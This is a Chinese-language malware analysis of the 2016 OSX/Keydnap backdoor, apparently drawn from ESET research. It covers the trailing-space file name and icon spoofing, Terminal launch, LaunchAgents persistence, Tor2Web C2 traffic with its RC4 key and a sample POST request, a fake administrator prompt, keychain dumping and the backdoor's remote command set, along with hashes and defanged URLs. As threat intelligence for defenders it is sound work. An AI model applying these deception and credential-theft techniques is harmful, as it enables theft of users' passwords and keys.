# [事件] OSX.Keydnap利用扩展名末尾隐藏空格与图片文本图标诱骗访达双击拉起终端并弹提权窗转储钥匙串案

* **攻击类型**：高危权限诱导 · 伪造文件扩展名（尾随空格）+ 资源叉图标欺骗 + 原生管理员提权弹窗钓鱼窃密
* **活跃时间与地区**：2016 年 5 月至 2016 年 7 月（下载器样本最早于 2016-05-03 现身 VirusTotal，后门版本 1.3.1 最早见于 2016 年 5 月、1.3.5 见于 2016 年 6 月，ESET 于 2016-07-06 公开披露） · 全球范围针对 OS X / macOS 用户（ESET 指出具体受害人数与初始投递渠道尚不明确；部分近期样本嵌入地下黑客论坛 C2 面板如 BlackHat-TDS Panel 或信用卡数据转储截图作为诱饵，推测目标可能涉及地下论坛用户或安全研究人员）
* **涉事软件与样本**：
  * **恶意家族**：`OSX/Keydnap`（下载器检出名 `OSX/TrojanDownloader.Keydnap.A`，后门检出名 `OSX/Keydnap.A`）
  * **伪装载体文件名**：`.zip` 压缩包内的无签名 Mach-O 可执行下载器，包括 `"info_list.txt "`、`"screenshot_2016-06-28-01.jpg "`、`"screenshot.jpg "`、`"CVdetails.doc "`、`"logo.jpg "`、`"screenshot_9324 2.jpg "`（扩展名末尾均含不可见空格字符，且通过 Resource Fork 绑定标准 JPEG 或 TXT 图标）
  * **后门驻留组件与路径**：`icloudsyncd`（落盘目录 `Library/Application Support/com.apple.iCloud.sync.daemon/`，同目录含 `process.id` 与 `build.id`；持久化项 `/Library/LaunchAgents/` 或 `$USER/Library/LaunchAgents/` 下的 `.plist`；进程 `argv[0]` 篡改为 `/usr/libexec/icloudsyncd –launchd netlogon.bundle`）
  * **已知构建代号（`build_name`）**：`elitef*ck`、`ccshop`、`transmission`
  * **后门下载 URL 与诱饵 URL**：`hxxp://dev.aneros.com/media/icloudsyncd`、`hxxp://freesafesoft.com/icloudsyncd`、`hxxp://lovefromscratch.ca/wp-admin/css/icloudsyncd`、`hxxp://lovefromscratch.ca/wp-admin/CVdetails.doc`
  * **C2 服务器（经 `onion.to` Tor2Web HTTPS 代理）**：`hxxps://g5wcesdfjzne7255.onion.to/`（v1.3.1，披露时已下线）、`hxxps://r2elajikcosf7zee.onion.to/`（v1.3.5，披露时仍在线）
  * **已知样本 SHA-1 哈希**：
    * 下载器：`07cd177f5baf8c1bdbbae22f1e8f03f22dfdb148`（`"info_list.txt "`）、`78ba1152ef3883e63f10c3a85cbf00f2bb305a6a`（`"screenshot_2016-06-28-01.jpg "`）、`773a82343367b3d09965f6f09cc9887e7f8f01bf`（`"screenshot.jpg "`）、`dfdb38f1e3ca88cfc8e9a2828599a8ce94eb958c`（`"CVdetails.doc "`）、`2739170ed195ff1b9f00c44502a21b5613d08a58`（`"CVdetails.doc "`）、`e9d4523d9116b3190f2068b1be10229e96f21729`（`"logo.jpg "`）、`7472102922f91a78268430510eced1059eef1770`（`"screenshot_9324 2.jpg "`）
    * 后门：`a4bc56f5ddbe006c9a68422a7132ad782c1aeb7b`（v1.3.1）、`abf99129e0682d2fa40c3a1a1ad9e0c701e14a4`（v1.3.5）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：ZIP 伪装打包与资源叉图标欺骗

* **行为序列与强迫交互**：
  1. 攻击者将无签名 Mach-O 可执行下载器打包进 `.zip` 压缩包分发（ESET 推测可能通过垃圾邮件附件或不可信网站下载等途径投递）。
  2. 压缩包内可执行文件的扩展名末尾刻意添加了一个空格字符（例如 `"screenshot.jpg "`、`"info_list.txt "`、`"CVdetails.doc "`），同时在压缩包的 Resource Fork（资源叉）中写入与 OS X 访达（Finder）标准 JPEG 图片或 TXT 文本文档完全一致的图标。
  3. 受害者下载并解压 `.zip` 后，在访达窗口中看到的是一份带有标准 JPEG/TXT 缩略图标且文件名看似正常图片或文档的文件，无法通过常规界面直接察觉末尾隐藏空格。
* **真实诱骗原话 / 界面文案**：

> **【访达界面伪装文件名与图标标签】**
> * `screenshot.jpg `、`info_list.txt `、`screenshot_2016-06-28-01.jpg `、`CVdetails.doc `、`logo.jpg `、`screenshot_9324 2.jpg `（均附带 Finder 标准 `JPEG` 或文本文档图标，用以掩盖实际 `Unix executable` 属性）

![阶段 1 实景（报告原图）：Finder 下载目录中同时显示 screenshot.zip 与伪装成 JPEG 图片图标的恶意文件 screenshot.jpg（实际扩展名末尾带空格）](../../../../assets/report_screenshots/p1_perm/www-eset-com-2033e340b4_9ab73524.png)

#### 阶段 2：访达双击拉起 Terminal 与闪现自替换掩护

* **行为序列与强迫交互**：
  1. 受害者在未触发或绕过 Safari/Gatekeeper 拦截的情况下，于访达中双击该伪装文件试图预览图片或阅读文档。
  2. 由于扩展名末尾含有一个空格，macOS 不会调用 Preview（预览）或 TextEdit（文本编辑），而是将其识别为可执行文件并直接拉起 Terminal（终端）运行下载器。
  3. 下载器运行后立即执行四步掩护流程：从远程 URL 下载并启动 `icloudsyncd` 后门组件；使用内嵌 Base64 编码或联网下载的真实诱饵文档（如面试题文档、BlackHat-TDS 面板截图、Firefox 20 关于页面截图、银行卡转储或公司 Logo）直接覆盖替换掉下载器 Mach-O 文件自身；调用 Preview 打开该诱饵文档；立即关闭刚刚弹出的 Terminal 窗口（实测在 OS X El Capitan 上 Terminal 图标仅在 Dock 闪烁极短瞬间随即切换为 Preview，原目录中恶意可执行文件也随之消失，仅留存真图片与原始 ZIP）。
* **真实诱骗原话 / 界面文案**：

> **【访达界面伪装文件名与诱饵展示】**
> * 下载器对外伪装为 `screenshot.jpg `、`info_list.txt `、`CVdetails.doc ` 等图片/文档并绑定 `JPEG` / `TXT` 预览图标；运行后立即用内嵌或远程获取的真实诱饵文档（如 `"Most Common Interview Questions"` 面试题、`BlackHat-TDS Panel` 截图、Firefox 20 关于截图、`sanelite logo` 等）替换自身并调用预览打开。

![阶段 2 实景（报告原图）：Finder 文件简介（Get Info）窗口标注显示文件类型实为 Unix executable、扩展名末尾光标处存在隐藏空格、默认打开方式为 Terminal 且预览图标伪造为 JPEG](../../../../assets/report_screenshots/p1_perm/www-eset-com-2033e340b4_be7e68ba.png)

#### 阶段 3：LaunchAgents 伪装驻留与 Tor2Web 加密上线

* **行为序列与强迫交互**：
  1. `icloudsyncd` 后门组件启动后，将自身可执行文件写入 `Library/Application Support/com.apple.iCloud.sync.daemon/icloudsyncd`，并在同目录下保存运行进程 PID（`process.id`）与构建代号（`build.id`）。
  2. 根据当前权限向 `/Library/LaunchAgents/`（root 权限）或 `$USER/Library/LaunchAgents/`（普通用户权限）写入 `.plist` 自启配置以实现重启持久化；若已取得管理员权限，还会将 `icloudsyncd` 属主设为 `root:admin` 并添加 `setuid` 与 `setgid` 标志，确保后续始终以 root 身份运行。
  3. 为隐蔽进程路径，后门主动将进程 `argv[0]` 替换为 `/usr/libexec/icloudsyncd –launchd netlogon.bundle`，使 `ps ax` 进程列表呈现出似系统服务的外观。
  4. 后门通过 `onion.to` Tor2Web HTTPS 代理连接 `.onion` C2 服务器，上报由 `IOPlatformUUID`、`IOPlatformSerialNumber` 与 Mac 型号标识拼合生成的 SHA-256 `bot_id`，以及经 RC4 加密的系统型号、后门版本、构建代号、内核版本、外网 IP（取自 `ipify.org`）及 `has_root` 状态。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的具体文字话术（主要为系统目录、LaunchAgents 与进程名 `com.apple.iCloud.sync.daemon` / `/usr/libexec/icloudsyncd –launchd netlogon.bundle` 伪装）。

#### 阶段 4：监听新进程并弹出原生管理员提权框窃取钥匙串

* **行为序列与强迫交互**：
  1. 若后门初始上线时尚未具备 root 权限（`has_root=0`），攻击者可通过 C2 下发任务指令 ID `8`（`Request administrator privileges the next time the user runs an application`）。
  2. 收到指令后，`icloudsyncd` 开始轮询监控系统的用户进程总数；一旦检测到 **2 秒内新建了 2 个新进程**（即判定受害者刚刚主动启动了某款应用程序），便立刻借机弹出一个与 OS X 系统原生管理员认证完全一致的密码输入框。
  3. 受害者误以为是刚打开的正常应用或系统组件需要授权而输入本机管理员账密，后门立即利用该凭据提权至 `root` 长期驻留。
  4. 获得 `root` 权限后，后门直接复用 GitHub 开源 PoC 工具 `Keychaindump` 的逻辑读取 `securityd` 进程内存，定位用户钥匙串解密密钥并解密全部钥匙串凭据与密钥，通过 `/api/osx/keychain` 接口 RC4 加密外传至 C2。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 后门在检测到用户启动新程序（2 秒内创建 2 个新进程）的瞬间，以 `icloudsyncd` 身份弹出一个外观与 OS X 系统在应用请求管理员权限时完全相同的标准认证弹窗，诱导用户输入管理员密码（报告未收录该弹窗内的完整逐字英文原文）。

---

### 真实样本静态逆向与代码对抗特征

* **变种 UPX 3.91 混淆加壳**：
  * 下载器未加壳，后门二进制使用经修改的 UPX 3.91 打包：将 UPX 头部魔数 `UPX!` 替换为 `ASS7`；解压后的代码段与字符串段先经过 `0x01` 异或处理，自解压时先解码再调用原始二进制 `main` 函数。
* **进程名 `argv[0]` 篡改**：
  ```text
  $ ps ax
  [...]
   566 ?? Ss 0:00.01 /usr/libexec/icloudsyncd -launchd netlogon.bundle
  [...]
  ```
* **Keychaindump 内存转储复用**：
  * 后门函数列表中直接保留开源工具 `Keychaindump` 的同名函数，通过读取系统守护进程 `securityd` 内存搜索钥匙串解密密钥。
* **C2 通信协议与 RC4 解密载荷**：
  * 全部 HTTP 接口均以 `/api/osx/` 开头，包括 `/api/osx/started`、`/api/osx/keychain`、`/api/osx/get_task?bot_id={botid}&version={version}`、`/api/osx/cmd_executed`、`/api/osx/task_complete?bot_id={botid}&task_id={taskid}`。
  * POST 请求包含 `bot_id` 与 `data`（外传钥匙串时使用 `keychain` 字段），其中 `data` 使用固定 RC4 密钥 `u2RLhh+!LGd9p8!ZtuKcN` 加密并经 Base64 编码：
  ```http
  POST /api/osx/started HTTP/1.1
  Host: r2elajikcosf7zee.onion.to
  Accept: */*
  Content-Length: 233
  Content-Type: application/x-www-form-urlencoded

  bot_id=9a8965ba04e72909f36c8d16aa801794c6d905d045c2b704e8f0a9bbb97d3eb8&data=psX0DKYB0u...5TximyY%2BQY%3D
  ```
  ```text
  > rc4decrypt(base64decode("psX0DKYB0u...5TximyY+QY="), "u2RLhh+!LGd9p8!ZtuKcN")
  device_model=MacBookPro9,2
  bot_version=1.3.5
  build_name=elitef*ck
  os_version=15.5.0
  ip_address=4.5.6.7
  has_root=0
  ```
* **C2 下发远控任务指令集（`get_and_execute_tasks` 支持 10 种指令 ID `0`–`9`）**：
  * `0`：卸载 Keydnap 并退出
  * `1`：从 Base64 编码文件更新后门
  * `2`：从指定 URL 更新后门
  * `3`：解码并执行 Base64 编码文件
  * `4`：解码并执行 Base64 编码 Python 脚本
  * `5`：从 URL 下载并执行文件
  * `6`：从 URL 下载并执行 Python 脚本
  * `7`：执行系统命令并将输出回传 C2
  * `8`：监控到用户下次运行应用时请求管理员权限
  * `9`：解码执行或停止名为 `authd_service` 的 Base64 编码文件（疑似针对特定目标的三阶段载荷）

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [New OSX/Keydnap Malware Is Hungry for Credentials - ESET Research](https://www.eset.com/blog/en/research/new-osxkeydnap-malware-hungry-credentials)
  * [ESET Investigates Keydnap Backdoor Deceiving Finder Users via Icon and Admin Window](https://www.eset.com/us/about/newsroom/press-releases/eset-investigates-keydnap-a-new-backdoor-stealing-credentials-on-os-x)
* [ESET Investigates Keydnap, a New Backdoor Stealing Credentials on OS X - ESET](https://www.eset.com/afr/about/newsroom/press-releases-afr/research/eset-investigates-keydnap-a-new-backdoor-stealing-credentials-on-os-x-1-1)
